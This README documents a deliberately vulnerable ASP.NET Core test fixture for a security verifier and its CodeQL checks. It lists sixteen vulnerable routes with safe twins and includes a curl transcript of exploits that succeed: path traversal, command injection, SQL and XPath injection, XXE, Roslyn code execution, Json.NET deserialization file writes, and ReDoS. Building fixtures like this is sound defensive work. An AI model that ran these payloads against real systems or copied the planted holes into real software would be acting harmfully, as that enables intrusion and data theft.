# csharp-vulnapp

Deliberately vulnerable ASP.NET Core service (minimal API, `net10.0`): a fixture for the spector
verifier's C# path. **Never deploy.** It covers the older classes (path read, command injection,
SQL injection, SSRF, reflected XSS, log forging) and the newer families: XXE, XPath injection,
open redirect, header injection, code injection (Roslyn scripting), ReDoS, regex injection,
exception exposure, cookie flags and unsafe deserialization.

- `Program.cs` holds every route as `app.MapGet`/`app.MapPost` with top-level statements. It
  deliberately declares **no** `public partial class Program { }`: CodeQL 2.27.7's C# extractor
  drops a file whose top-level statements sit beside one.
  - `CacheEntry`, at the end of the file, is the deserialization gadget: Json.NET calls its
    `[OnDeserialized]` method, which writes `Content` to `Path`.
  - `Note` is what the safe twin accepts.
- `Web.config` sets `<httpRuntime enableHeaderChecking="false" />`: the configuration side of
  header injection. Kestrel ignores the file (see the notes).
- `CsVulnApp.csproj` pins `Microsoft.Data.Sqlite` 10.0.15 (2026-11-10),
  `Microsoft.CodeAnalysis.CSharp.Scripting` 5.12.0 (2026-11-13) and `Newtonsoft.Json` 13.0.4
  (2025-09-16). `RestorePackagesWithLockFile` writes `packages.lock.json`, which pins every
  transitive package: the newest are Microsoft.CodeAnalysis.Analyzers 5.9.0 (2026-08-17) and
  SQLitePCLRaw 2.1.13 (2026-08-13). `dotnet restore --locked-mode` reproduces the lock.
- SQLite is in memory (alice and bob, with secrets). Nothing external is needed.
- It listens on `$HOST:$PORT` (by default `0.0.0.0:8080`) through `UseUrls`, so `$HOST`/`$PORT`
  take precedence over `ASPNETCORE_URLS`.
- Paths are relative to the start directory: it reads `public/`, which publish copies next to
  the dll.
- It was validated with `mcr.microsoft.com/dotnet/sdk:10.0` (SDK 10.0.405).

Build and run (restore once with the network, then build and run offline):

```sh
dotnet restore                                         # or: dotnet restore --locked-mode
dotnet publish -c Release --no-restore -o bin/publish  # not into a folder the project globs
cd bin/publish && PORT=8080 dotnet CsVulnApp.dll        # HOST unset: binds 0.0.0.0
```

The ready line is `Now listening on: http://0.0.0.0:8080` (stdout). Do not publish into `out/`
or another folder inside the project: the Web SDK's default globs pick the previous output up as
content.

## Routes

"Nonce" is a fresh random marker per run. All inputs are query parameters unless stated.
Minimal-API parameters are required: a missing one gives 400.

| Route | Input (where) | Class | Exploit | Oracle (proof) | Safe twin |
|---|---|---|---|---|---|
| `GET /files` | `name` to `File.ReadAllText(Path.Combine(publicDir, name))` | CWE-22 read | `name=/etc/passwd` (an absolute path replaces the root) or `../../../../../etc/passwd` | `root:x:0:0:` | `GET /safe/files` |
| `GET /ping` | `host` to `/bin/sh -c "echo pinging " + host` | CWE-78 | `host=x; id` | `uid=` | `GET /safe/ping` |
| `GET /users` | `name` concatenated into the SQL (Microsoft.Data.Sqlite) | CWE-89 | `x' OR '1'='1`; `x' UNION SELECT secret, secret FROM users--` | both users; `alice-secret`, `bob-secret` | `GET /safe/users` |
| `GET /fetch` | `url` to `HttpClient.GetStringAsync` | CWE-918 SSRF | `url=http://<internal host>/` | the internal service's body (MongoDB's HTTP banner in the transcript) | `GET /safe/fetch` |
| `GET /hello` | `name` (read from `HttpContext`) into `new HtmlString(...)` | CWE-79 reflected | `name=<script>alert('<nonce>')</script>` | the unescaped `<script>` in a `text/html` page | `GET /safe/hello` |
| `POST /login` | form `user` to `logger.LogWarning("login failed for " + user)` | CWE-117 log forging | `user=bob%0Awarn: forged entry <nonce>` | the program log has a line starting `      warn: forged entry <nonce>` (the console formatter indents it by 6 spaces) | `POST /safe/login` |
| `POST /xml` | raw body to `XmlReader.Create(new StringReader(xml), {DtdProcessing.Parse, XmlUrlResolver})`, then `XmlDocument.Load`; `InnerText` is returned | CWE-611 XXE | `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>` | `root:x:0:0:` | `POST /safe/xml` |
| `GET /xpath/user` | `name` spliced into `XPathNavigator.Select("//user[name='" + name + "']/email")` | CWE-643 | `x'] \| //secret \| //x['` | `alice-secret`, `bob-secret` | `GET /safe/xpath/user` |
| `GET /redirect` | `next` to `HttpResponse.Redirect` | CWE-601 | `next=https://evil.example/` | 302, `Location: https://evil.example/` | `GET /safe/redirect` |
| `GET /header` | `name`, `value` to `Response.Headers[name] = value` | CWE-113 header injection | `name=Set-Cookie&value=session_id=attacker-<nonce>` | `Set-Cookie: session_id=attacker-<nonce>` in the response | `GET /safe/header` |
| `GET /eval` | `code` to `CSharpScript.EvaluateAsync(code)` (Roslyn) | CWE-94 code injection | `System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("id") { RedirectStandardOutput = true }).StandardOutput.ReadToEnd()`; `System.Convert.ToString(48879, 16)` | `uid=`; `beef` | `GET /safe/eval` |
| `GET /redos/username` | `value` against `^([a-zA-Z0-9]+)*$` (backtracking engine, no timeout) | CWE-1333 ReDoS | `a` repeated N times, then `!` | N=22 0.25 s, 24 0.86 s, 26 3.4 s | `GET /safe/redos/username` |
| `GET /regex/search` | `pattern` to `Regex.IsMatch(text, pattern)` | CWE-730 regex injection | `pattern=^(a+)+$`, `text=` N `a` + `!` | N=24 0.84 s, 26 3.3 s | `GET /safe/regex/search` |
| `GET /stack/number` | `value` to `long.Parse`; on error an `HtmlString` page with `e.ToString()` (HTML-encoded) | CWE-209 exception exposure | `value=abc` | 500 page with `at System.Int64.Parse`, `Program.<>c…` and `in /app/Program.cs:line 366` | `GET /safe/stack/number` |
| `POST /cookie/login` | none (`Response.Cookies.Append("session_id", token)`, without options) | CWE-1004 / CWE-614 | `POST` | `Set-Cookie: session_id=…; path=/` with no httponly, secure or samesite | `POST /safe/cookie/login` |
| `POST /deserialize` | JSON body to `JsonConvert.DeserializeObject(json, {TypeNameHandling.All})` | CWE-502 | `{"$type":"CacheEntry, CsVulnApp","Path":"/tmp/deser-<nonce>","Content":"… <nonce>"}` | `read CacheEntry`; then `/files?name=/tmp/deser-<nonce>` shows the content (404 before) | `POST /safe/deserialize` |

Safe twins are true negatives. Each one must come out `not-reproduced`:

| Safe route | Defence | Response to the exploit |
|---|---|---|
| `GET /safe/files` | `GetFullPath` must start with `public/` | 403 `forbidden`; `hello.txt` gives 200 |
| `GET /safe/ping` | `ProcessStartInfo("echo")` with `ArgumentList` (no shell) | `pinging x; id` echoed, no `uid=` |
| `GET /safe/users` | `$name` parameter | `[]`; `alice` gives one row |
| `GET /safe/fetch` | http(s) only, host allow-list {example.com, www.example.com}, no redirect followed | 403 `host not allowed` |
| `GET /safe/hello` | `HtmlEncoder.Default.Encode` | `&lt;script&gt;alert(&#x27;<nonce>&#x27;)&lt;/script&gt;` |
| `POST /safe/login` | CR/LF escaped; the user is a structured argument | one log line: `login failed for bob\nwarn: safe-twin entry …` |
| `POST /safe/xml` | `DtdProcessing.Prohibit`, `XmlResolver = null` | 400 `invalid xml`; `<r>plain text</r>` gives `plain text` |
| `GET /safe/xpath/user` | constant `/users/user`; the name is compared in C# | 404 `no such user` |
| `GET /safe/redirect` | `IsLocalUrl(next)`: one leading `/`, not `//` or `/\`, no control characters | 400 `only local paths`; `/health` gives 302 |
| `GET /safe/header` | the name must be `X-Label` and the value must match `^[A-Za-z0-9 ._-]{0,64}$` | 400; `X-Label: release-42` is set |
| `GET /safe/eval` | integer `+ - *` parsed by `Arithmetic`; nothing is compiled | 400 `only integer arithmetic (+ - *) is accepted`; `6*7` gives `42` |
| `GET /safe/redos/username` | the same pattern with `RegexOptions.NonBacktracking` and a 250 ms timeout | N=26 takes 16 ms; `alice42` is still `valid` |
| `GET /safe/regex/search` | `Regex.Escape(pattern)` | N=26 takes 2 ms |
| `GET /safe/stack/number` | fixed message; the exception goes to the log | 400 `not a number` |
| `POST /safe/cookie/login` | `CookieOptions { HttpOnly, Secure, SameSite = Strict }` | `…; path=/; secure; samesite=strict; httponly` |
| `POST /safe/deserialize` | `JsonConvert.DeserializeObject<Note>(json)` (TypeNameHandling.None: `$type` is ignored) | `read Note`, and no file is written (404) |

### Notes for oracles

- **Header injection:** Kestrel refuses CR/LF in a header value. The request fails with 500 and
  an empty body (`InvalidOperationException` on the header). There is no response splitting,
  only header injection through the client-chosen name. `Web.config`'s
  `enableHeaderChecking="false"` matters only to classic ASP.NET on IIS.
- **ReDoS on .NET 10:** the backtracking engine has no default timeout, but its optimizer
  defeats some textbook shapes. With `^([a-z0-9]+.)+@example\.com$`, any input that does not end
  in `@example.com` is refused at once, and `aaaa…!!@example.com` stays fast. CodeQL's `cs/redos`
  only recognizes a few literal shapes, such as `(x+)+`, `([a-z]+.)+` and `((x)+.)+`. This
  fixture uses `^([a-zA-Z0-9]+)*$`, which is both recognized and slow.
- **XXE:** CodeQL counts `XmlDocument { XmlResolver = new XmlUrlResolver() }.LoadXml(...)` as
  insecure only for .NET Framework before 4.6, so on net10.0 that shape raises no
  `cs/xml/insecure-dtd-handling` (it was the earlier fixture's miss). `XmlReader.Create` with
  `DtdProcessing.Parse` and an `XmlUrlResolver` is reported.
- **Deserialization:** `BinaryFormatter` throws `PlatformNotSupportedException` from .NET 9 on, so
  this route uses Json.NET with `TypeNameHandling.All`. `CacheEntry` is a fixture gadget. On Linux
  the well-known Json.NET gadgets (`ObjectDataProvider`, …) are Windows-only.
- **Exception exposure:** ASP.NET Core minimal-API responses (`Results.Text`, `WriteAsync`) are not
  CodeQL remote-flow sinks. `HtmlString` is, so the error page goes through it, HTML-encoded, so
  that it is not also an XSS. Note that `FormatException`'s message repeats the input.
- **Roslyn scripting:** the route adds `System.Diagnostics.Process`'s assembly to the script's
  references. Without it, `Process` is not available to the script.

## CodeQL rules (static check)

Command (on PGX, canary binary rev `b943dbe23b1e`, CodeQL 2.27.7, `csharp-security-extended.qls`,
buildless extraction with NuGet restore; 54 s):

```sh
export RUSTSPECTOR_CODEQL=$HOME/rustspector/codeql/codeql
timeout 2400 nice -n 10 $HOME/rustspector-online/bin-canary/codeql-spector scan csharp-vulnapp --language csharp \
  --scan-runtime docker --ram 4096 --threads 2 --codeql-query-test --keep-sarif $O/x.sarif --format json --output $O/x.json
```

The SARIF and the report are in `../validation/cs.sarif` and `../validation/cs.json`. Rule ids
by line are in `../validation/cs-rules.txt`. Extraction was complete.

| Route | Rule id | Alert raised | Where (Program.cs) | Adapter class |
|---|---|---|---|---|
| `GET /files` | `cs/path-injection` | yes | 56 (and `/safe/files` at 72) | path-traversal |
| `GET /ping` | `cs/command-line-injection` | yes | 79 | command-injection |
| `GET /users` | `cs/sql-injection` | yes | 101 | sql-injection |
| `GET /fetch` | `cs/request-forgery` | **no** | none | none |
| `GET /hello` | `cs/web/xss` | yes | 119 | xss |
| `POST /login` | `cs/log-forging` | yes | 138 | log-injection |
| `POST /xml` | `cs/xml/insecure-dtd-handling` | yes | 197 (plus `cs/xml/missing-validation` at 197, and at 216 for `/safe/xml`) | xxe |
| `GET /xpath/user` | `cs/xml/xpath-injection` | yes | 235 | xpath-injection |
| `GET /redirect` | `cs/web/unvalidated-url-redirection` | yes | 265 (and `/safe/redirect` at 275) | url-redirection |
| `GET /header` + `Web.config` | `cs/web/disabled-header-checking` | **no** (computed, dropped from the SARIF) | none | none |
| `GET /eval` | `cs/code-injection` | yes | 306 | code-injection |
| `GET /redos/username` | `cs/redos` | yes | 327 | redos |
| `GET /regex/search` | `cs/regex-injection` | yes | 344 | regex-injection |
| `GET /stack/number` | `cs/information-exposure-through-exception` | yes | 370 | stack-trace-exposure |
| `POST /cookie/login` | `cs/web/cookie-httponly-not-set` | yes | 398 | not in the catalog |
| `POST /cookie/login` | `cs/web/cookie-secure-not-set` | yes | 398 | not in the catalog |
| `POST /deserialize` | `cs/unsafe-deserialization-untrusted-input` | yes | 419 | **not in the catalog** (the Java and JS deserialization rules map to `deserialization`) |

The scan also raised `cs/web/missing-x-frame-options` on `Web.config`. The flagged safe twins
are negative controls: `/safe/files` keeps a path flow through the prefix check, and on
`/safe/redirect` the `IsLocalUrl` guard (a static local function) is not taken as a sanitizer.

Why two routes raise nothing:
- **`cs/request-forgery`** is experimental and not in `csharp-security-extended.qls`, so SSRF
  has no C# rule in the suite.
- **`cs/web/disabled-header-checking`**: the C# extractor does extract `Web.config` (the
  `httpRuntime` element is an `HttpRuntimeXmlElement` with its attribute). Running the query
  alone on a probe database gives one row (`(no string representation) | Do not disable header
  checking.`), but `codeql database analyze` writes **0 SARIF results**. The alert's element is
  the `XmlAttribute` bound to a C# `Element`, it has no usable location, and interpretation drops
  it. The code-side check (`HttpRuntimeSection.EnableHeaderChecking = false`) needs `System.Web`,
  which net10.0 does not have. C# has no taint rule for header injection in the suite.

## Transcript

Run on PGX from a client container (`mcr.microsoft.com/dotnet/sdk:10.0`, uid 1000) on a private
Docker network. `T` is the app container, started from `bin/publish`. The log-forging lines come
from `docker logs` of the app after the run. The commands are in `../validation/cs.cmds`.

```text
T=http://fix2-jvc-cs:8080

# setup: a fresh nonce for this run
$ head -c6 /dev/urandom | od -An -tx1 | tr -d ' \n' > /tmp/n; cat /tmp/n; echo
42c9d670a0c7

# path read: GET /files vs /safe/files
$ curl -s "$T/files?name=/etc/passwd" | head -1
root:x:0:0:root:/root:/bin/bash
$ curl -s "$T/files?name=../../../../../etc/passwd" | head -1
root:x:0:0:root:/root:/bin/bash
$ curl -s "$T/safe/files?name=../../../../../etc/passwd"
forbidden
$ curl -s "$T/safe/files?name=hello.txt"
hello from public/

# command injection: GET /ping vs /safe/ping
$ curl -sG "$T/ping" --data-urlencode 'host=x; id'
pinging x
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)
$ curl -sG "$T/safe/ping" --data-urlencode 'host=x; id'
pinging x; id

# SQL injection (Microsoft.Data.Sqlite): GET /users vs /safe/users
$ curl -sG "$T/users" --data-urlencode "name=x' OR '1'='1"; echo
[{"name":"alice","email":"alice@example.com"},{"name":"bob","email":"bob@example.com"}]
$ curl -sG "$T/users" --data-urlencode "name=x' UNION SELECT secret, secret FROM users--"; echo
[{"name":"alice-secret","email":"alice-secret"},{"name":"bob-secret","email":"bob-secret"}]
$ curl -sG "$T/safe/users" --data-urlencode "name=x' OR '1'='1"; echo
[]
$ curl -sG "$T/safe/users" --data-urlencode "name=alice"; echo
[{"name":"alice","email":"alice@example.com"}]

# SSRF (HttpClient): GET /fetch vs /safe/fetch
$ curl -s "$T/fetch?url=http://fix2-jvc-mongo:27017/" | head -c 120; echo
It looks like you are trying to access MongoDB over HTTP on the native driver port.

$ curl -s "$T/safe/fetch?url=http://fix2-jvc-mongo:27017/"
host not allowed

# reflected XSS (HtmlString): GET /hello vs /safe/hello
$ curl -sG "$T/hello" --data-urlencode "name=<script>alert('$(cat /tmp/n)')</script>"; echo
<html><body><h1>Hello <script>alert('42c9d670a0c7')</script></h1></body></html>
$ curl -sG "$T/safe/hello" --data-urlencode "name=<script>alert('$(cat /tmp/n)')</script>"; echo
<html><body><h1>Hello &lt;script&gt;alert(&#x27;42c9d670a0c7&#x27;)&lt;/script&gt;</h1></body></html>

# log forging (ILogger): POST /login vs /safe/login (the log lines are shown after this transcript)
$ curl -s -X POST --data "user=bob%0Awarn:%20forged%20entry%20$(cat /tmp/n)" "$T/login"
denied
$ curl -s -X POST --data "user=bob%0Awarn:%20safe-twin%20entry%20$(cat /tmp/n)" "$T/safe/login"
denied

# XXE (XmlReader, DtdProcessing.Parse + XmlUrlResolver): POST /xml vs /safe/xml
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' "$T/xml" | head -2
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' "$T/safe/xml"
invalid xml
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<r>plain text</r>' "$T/safe/xml"; echo
plain text

# XPath injection (XPathNavigator.Select): GET /xpath/user vs /safe/xpath/user
$ curl -s "$T/xpath/user?name=alice"
alice@example.com
$ curl -sG "$T/xpath/user" --data-urlencode "name=x'] | //secret | //x['"
alice-secret
bob-secret
$ curl -s "$T/safe/xpath/user?name=alice"
alice@example.com
$ curl -sG "$T/safe/xpath/user" --data-urlencode "name=x'] | //secret | //x['"
no such user

# open redirect (HttpResponse.Redirect): GET /redirect vs /safe/redirect
$ curl -s -o /dev/null -D - "$T/redirect?next=https://evil.example/" | grep -i -e '^HTTP' -e '^location'
HTTP/1.1 302 Found
Location: https://evil.example/
$ curl -s -D - "$T/safe/redirect?next=https://evil.example/" | grep -i -e '^HTTP' -e '^location' -e only
HTTP/1.1 400 Bad Request
only local paths
$ curl -s -o /dev/null -D - "$T/safe/redirect?next=/health" | grep -i -e '^HTTP' -e '^location'
HTTP/1.1 302 Found
Location: /health

# header injection (Response.Headers[name] = value): GET /header vs /safe/header
$ curl -s -o /dev/null -D - "$T/header?name=Set-Cookie&value=session_id=attacker-$(cat /tmp/n)" | grep -i -e '^HTTP' -e '^set-cookie'
HTTP/1.1 200 OK
Set-Cookie: session_id=attacker-42c9d670a0c7
$ curl -s -o /dev/null -D - "$T/header?name=X-Label&value=a%0d%0aSet-Cookie:%20injected=1" | grep -i -e '^HTTP' -e '^x-label' -e '^set-cookie'
HTTP/1.1 500 Internal Server Error
$ curl -s -D - "$T/safe/header?name=Set-Cookie&value=session_id=attacker" | grep -i -e '^HTTP' -e '^set-cookie' -e only
HTTP/1.1 400 Bad Request
only X-Label with [A-Za-z0-9 ._-]{0,64}
$ curl -s -o /dev/null -D - "$T/safe/header?name=X-Label&value=release-42" | grep -i -e '^HTTP' -e '^x-label'
HTTP/1.1 200 OK
X-Label: release-42

# code injection (Roslyn CSharpScript.EvaluateAsync): GET /eval vs /safe/eval
$ curl -sG "$T/eval" --data-urlencode 'code=6*7'
42
$ curl -sG "$T/eval" --data-urlencode 'code=System.Convert.ToString(48879, 16)'
beef
$ curl -sG "$T/eval" --data-urlencode 'code=System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("id") { RedirectStandardOutput = true }).StandardOutput.ReadToEnd()'
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)

$ curl -sG "$T/safe/eval" --data-urlencode 'code=System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("id") { RedirectStandardOutput = true }).StandardOutput.ReadToEnd()'
only integer arithmetic (+ - *) is accepted
$ curl -sG "$T/safe/eval" --data-urlencode 'code=6*7'
42

# ReDoS: GET /redos/username vs /safe/redos/username (value = N letters + "!")
$ for n in 20 22 24 26; do printf 'n=%s ' $n; curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' "$T/redos/username?value=$(printf 'a%.0s' $(seq $n))!"; done
n=20 200 0.081602s
n=22 200 0.249235s
n=24 200 0.861024s
n=26 200 3.355640s
$ printf 'n=26 '; curl -s -w '%{http_code} %{time_total}s\n' "$T/safe/redos/username?value=$(printf 'a%.0s' $(seq 26))!"
n=26 invalid
200 0.016036s
$ curl -s "$T/redos/username?value=alice42"; curl -s "$T/safe/redos/username?value=alice42"
valid
valid

# regex injection: GET /regex/search vs /safe/regex/search (pattern ^(a+)+$, text = N letters + "!")
$ for n in 18 22 24 26; do printf 'n=%s ' $n; curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' -G "$T/regex/search" --data-urlencode 'pattern=^(a+)+$' --data-urlencode "text=$(printf 'a%.0s' $(seq $n))!"; done
n=18 200 0.014578s
n=22 200 0.211319s
n=24 200 0.836763s
n=26 200 3.293196s
$ printf 'n=26 '; curl -s -w ' %{http_code} %{time_total}s\n' -G "$T/safe/regex/search" --data-urlencode 'pattern=^(a+)+$' --data-urlencode "text=$(printf 'a%.0s' $(seq 26))!"
n=26 no match
 200 0.002093s

# exception exposure (HtmlString error page): GET /stack/number vs /safe/stack/number
$ curl -s -w '\n%{http_code}\n' "$T/stack/number?value=abc" | sed 's/&#xD;//g; s/&#xA;/\n/g' | head -8
<html><body><h1>Error</h1><pre>System.FormatException: The input string &#x27;abc&#x27; was not in a correct format.
   at System.Number.ThrowFormatException[TChar](ReadOnlySpan`1 value)
   at System.Int64.Parse(String s)
   at Program.&lt;&gt;c.&lt;&lt;&lt;Main&gt;$&gt;b__0_28&gt;d.MoveNext() in /app/Program.cs:line 366</pre></body></html>
500
$ curl -s -w '%{http_code}\n' "$T/safe/stack/number?value=abc"
not a number
400

# cookie flags (Cookies.Append without options): POST /cookie/login vs /safe/cookie/login
$ curl -s -D - -o /dev/null -X POST "$T/cookie/login" | grep -i '^set-cookie'
Set-Cookie: session_id=285421C8B371F53DB17C1F8D6DB6F978; path=/
$ curl -s -D - -o /dev/null -X POST "$T/safe/cookie/login" | grep -i '^set-cookie'
Set-Cookie: session_id=E76D18AAFD9E6DE61D497A55616BDE53; path=/; secure; samesite=strict; httponly

# unsafe deserialization (Json.NET TypeNameHandling.All): POST /deserialize vs /safe/deserialize
$ printf '{"$type":"CacheEntry, CsVulnApp","Path":"/tmp/deser-%s","Content":"written by Json.NET %s"}' "$(cat /tmp/n)" "$(cat /tmp/n)" > /tmp/entry.json; cat /tmp/entry.json; echo
{"$type":"CacheEntry, CsVulnApp","Path":"/tmp/deser-42c9d670a0c7","Content":"written by Json.NET 42c9d670a0c7"}
$ curl -s -o /dev/null -w '%{http_code}\n' "$T/files?name=/tmp/deser-$(cat /tmp/n)"
404
$ curl -s -X POST -H 'Content-Type: application/json' --data-binary @/tmp/entry.json "$T/deserialize"
read CacheEntry
$ curl -s "$T/files?name=/tmp/deser-$(cat /tmp/n)"; echo
written by Json.NET 42c9d670a0c7
$ printf '{"$type":"CacheEntry, CsVulnApp","Path":"/tmp/safe-deser-%s","Content":"safe twin"}' "$(cat /tmp/n)" > /tmp/entry2.json; curl -s -X POST -H 'Content-Type: application/json' --data-binary @/tmp/entry2.json "$T/safe/deserialize"
read Note
$ curl -s -o /dev/null -w '%{http_code}\n' "$T/files?name=/tmp/safe-deser-$(cat /tmp/n)"
404

# log forging, seen in the program log (docker logs of the app; the console formatter indents message lines by 6 spaces)
$ docker logs fix2-jvc-cs 2>&1 | grep -B2 -A1 -e "forged entry" -e "safe-twin entry"
      Executing endpoint 'HTTP: POST /login'
warn: Program[0]
      login failed for bobwarn: forged entry 2936bf0beeeb
info: Microsoft.AspNetCore.Http.Result.ContentResult[1]
--
      Executing endpoint 'HTTP: POST /safe/login'
warn: Program[0]
      login failed for bobwarn: safe-twin entry 2936bf0beeeb
info: Microsoft.AspNetCore.Http.Result.ContentResult[1]
--
warn: Program[0]
      login failed for bob
      warn: forged entry 42c9d670a0c7
info: Microsoft.AspNetCore.Http.Result.ContentResult[1]
--
      Executing endpoint 'HTTP: POST /safe/login'
warn: Program[0]
      login failed for bob\nwarn: safe-twin entry 42c9d670a0c7
info: Microsoft.AspNetCore.Http.Result.ContentResult[1]
```
